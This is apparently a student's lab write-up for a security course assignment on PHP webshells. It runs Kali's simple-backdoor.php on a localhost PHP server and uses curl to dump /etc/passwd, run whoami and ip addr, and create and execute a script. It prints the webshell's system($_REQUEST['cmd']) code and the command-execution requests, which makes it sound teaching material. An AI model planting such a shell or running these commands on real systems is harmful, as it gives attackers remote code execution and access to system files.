# SEC-335 Assignment 7.1 - WebShells

[![Lab](https://img.shields.io/badge/Lab-Penetration_Testing-blue)](https://github.com)
[![Tool](https://img.shields.io/badge/Tool-simple--backdoor.php-red)](https://github.com)
[![OS](https://img.shields.io/badge/OS-Kali_Linux-green)](https://github.com)

> **Attacker VM:** Kali Linux  
> **Working directory:** `~/sec335/week7/webshell`

---

## 📋 Table of Contents

- [Preparation](#-preparation)
- [PHP Web Server](#-php-web-server)
- [Deliverable 1 – /etc/passwd Dump](#-deliverable-1--etcpasswd-dump)
- [Deliverable 2 – IP Info, Current User, and Script Execution](#-deliverable-2--ip-info-current-user-and-script-execution)

---

## 🛠️ Preparation

### Goal: Set up the webshell directory with an HTML file and simple-backdoor.php.

**Step 1 – Navigate to the working directory and create the webshell folder**

Kali Terminal:
```bash
cd ~/sec335/week7
mkdir webshell
cd webshell
```

Why I ran this:

I kept everything inside my existing `week7` folder to stay consistent with my lab journal structure. Creating a dedicated `webshell` subdirectory keeps this assignment isolated from the Pippin work I did earlier.

**Step 2 – Create index.html**

Kali Terminal:
```bash
echo "WebShell Lab" > index.html
```

Why I ran this:

The assignment asked me to create an HTML file in the directory. This gives the PHP server a basic landing page to serve alongside the webshell.

**Step 3 – Copy simple-backdoor.php from Kali's built-in webshell library**

Kali Terminal:
```bash
cp /usr/share/webshells/php/simple-backdoor.php .
```

Why I ran this:

Kali ships with a collection of pre-built webshells at `/usr/share/webshells/`. Instead of writing one from scratch, I copied the simple-backdoor.php that the assignment specifically asked me to examine. This is the same type of tool I manually wrote in the Pippin lab, but this version has been a known exploit tool since 2006.

**Step 4 – Verify both files are present**

Kali Terminal:
```bash
ls -la
```

Why I ran this:

I confirmed both `index.html` and `simple-backdoor.php` were in the directory before starting the server.

---

## 🌐 PHP Web Server

### Goal: Start a local PHP web server that serves the webshell on localhost only.

**Step 1 – Start the PHP built-in server**

Kali Terminal:
```bash
php -S 127.0.0.1:8090 -t .
```

Why I ran this:

`php -S` starts PHP's built-in web server — the same concept as Python's `http.server` module but for PHP files. I bound it to `127.0.0.1` (loopback only) instead of `0.0.0.0` because listening on `0.0.0.0` would expose the webshell to anyone on the network. By keeping it on `127.0.0.1:8090`, only my own Kali machine can reach it. The `-t .` flag sets the document root to the current directory.

I kept this terminal open and opened a new tab for all further commands.

**Step 2 – Examine simple-backdoor.php**

Kali Terminal (new tab):
```bash
cat simple-backdoor.php
```

Why I ran this:

Before using the tool I wanted to understand exactly what it does. The core of the file is:

```php
if(isset($_REQUEST['cmd'])){
    echo "";
    $cmd = ($_REQUEST['cmd']);
    system($cmd);
    echo "";
    die;
}
```

Key things I noticed compared to the `webshell.php` I wrote for Pippin:

- It uses `$_REQUEST['cmd']` instead of `$_GET['cmd']` — `$_REQUEST` accepts both GET and POST parameters, making it more flexible
- `system($cmd)` passes the command directly to the OS shell and prints the output, same as what I used on Pippin
- Spaces in the URL need to be replaced with `+` because of how query strings encode spaces — not all webshells have this limitation

---

## 📄 Deliverable 1 – /etc/passwd Dump

### Goal: Prove remote code execution by dumping the local /etc/passwd file through the webshell.

**Step 1 – Use curl to run cat /etc/passwd through the webshell**

Kali Terminal:
```bash
curl "http://127.0.0.1:8090/simple-backdoor.php?cmd=cat+/etc/passwd"
```

Why I ran this:

This is the same proof-of-concept I demonstrated on Pippin. The `cmd` GET parameter is passed to `system()` inside the PHP file. Replacing the space between `cat` and `/etc/passwd` with `+` is required because of URL encoding rules — a space in a query string must be `+` or `%20`.

Since this is running on my own Kali machine (not pippin), the output shows my local Kali user accounts instead of pippin's accounts.

**Deliverable 1:**

<img width="782" height="768" alt="image" src="https://github.com/user-attachments/assets/b3ac6b5f-f1e1-4ac0-9b4a-0c66058fccd2" />

---

## 💻 Deliverable 2 – IP Info, Current User, and Script Execution

### Goal: Use the webshell to get IP info, identify the current user, create a script, make it executable, and run it.

**Step 1 – IP Address Information**

Kali Terminal:
```bash
curl "http://127.0.0.1:8090/simple-backdoor.php?cmd=ip+addr"
```

Why I ran this:

`ip addr` returns all network interface information. This confirms what IP address the machine is running on. The output showed `10.0.17.24` on `eth0`, which is my Kali attacker IP — same one I used in the Pippin reverse shell (`scan.php`).

**Step 2 – Current User**

Kali Terminal:
```bash
curl "http://127.0.0.1:8090/simple-backdoor.php?cmd=whoami"
```

Why I ran this:

This confirms which OS user the PHP web server process is running as. It returned `wu`, which is my Kali user — because I started the PHP server as `wu` without sudo. This is an important concept: on Pippin, the webshell ran as `apache` because Apache owned the web server process. The user context determines what the attacker can access on the target system.

**Step 3 – Create script.sh using echo through the webshell**

Kali Terminal:
```bash
curl "http://127.0.0.1:8090/simple-backdoor.php?cmd=echo+Hi+SEC-335%21+>+script.sh"
```

Why I ran this:

This demonstrates that the webshell can write files to the server's filesystem, not just read them. I used `%21` as the URL encoding for `!` because bash treats `!` as a history expansion character — passing it unencoded in the curl command caused a `bash: !: event not found` error on the first attempt. Switching to `%21` bypassed that issue entirely.

The empty `<pre></pre>` in the response confirmed the command ran — the output was redirected into `script.sh` rather than printed to the browser.

**Step 4 – Make script.sh executable through the webshell**

Kali Terminal:
```bash
curl "http://127.0.0.1:8090/simple-backdoor.php?cmd=chmod+%2Bx+script.sh"
```

Why I ran this:

Before running a shell script, it needs execute permission. I used `%2B` as the URL encoding for the literal `+` character in `chmod +x` — if I had typed `+` directly in the query string, it would have been interpreted as a space instead, breaking the command.

**Step 5 – Run script.sh through the webshell**

Kali Terminal:
```bash
curl "http://127.0.0.1:8090/simple-backdoor.php?cmd=bash+script.sh"
```

Why I ran this:

This executes the script I created. Running it through `bash` explicitly means I don't even need the execute bit set — but setting it first showed the full realistic workflow. The output printed `Hi SEC-335!` matching the example in the assignment.

**Step 6 – Verify the contents of script.sh**

Kali Terminal:
```bash
curl "http://127.0.0.1:8090/simple-backdoor.php?cmd=cat+script.sh"
```

Why I ran this:

I used `cat` to confirm the file actually contained what I wrote with echo. It returned `Hi SEC-335!` proving the write operation worked correctly through the webshell.

**Deliverable 2:**

<img width="773" height="767" alt="image" src="https://github.com/user-attachments/assets/8182c77f-5c2d-4afa-8cfe-e7f1789c12ae" />

---

## 💡 Key Concepts Learned

**PHP built-in web server vs Python's http.server**

`php -S` works just like `python3 -m http.server` but it actually executes PHP files instead of serving them as plain text. Python's server would serve `simple-backdoor.php` as raw source code — PHP's server runs it as code. This distinction matters a lot in a real engagement.

**127.0.0.1 vs 0.0.0.0**

Binding to `127.0.0.1` means only the local machine can connect. Binding to `0.0.0.0` exposes the service to the entire network. When testing a webshell locally, `127.0.0.1` is the safe choice. On Pippin, the misconfiguration was that the uploaded webshell was reachable from the network because Apache bound to all interfaces.

**URL encoding rules for curl**

| Character | URL Encoded | Reason |
|-----------|-------------|--------|
| space | `+` | Standard query string encoding |
| `+` | `%2B` | Literal plus must be escaped or it becomes a space |
| `!` | `%21` | Bash treats `!` as history expansion |
| `/` | `%2F` | Path separator must be escaped in some contexts |

**$_REQUEST vs $_GET**

`simple-backdoor.php` uses `$_REQUEST['cmd']` which accepts GET, POST, and cookie parameters. My Pippin webshell used `$_GET['cmd']` which only accepts URL query parameters. `$_REQUEST` is more flexible and therefore more dangerous from a defense perspective.

**Connection to Pippin lab**

On Pippin I exploited the FTP misconfiguration to upload `webshell.php` into the web-accessible `/upload` directory. This assignment shows the exact same mechanism in isolation — the `system($_REQUEST['cmd'])` pattern is what gave me remote code execution in both cases. The attack surface was different (FTP upload vs local PHP server) but the webshell behavior is identical.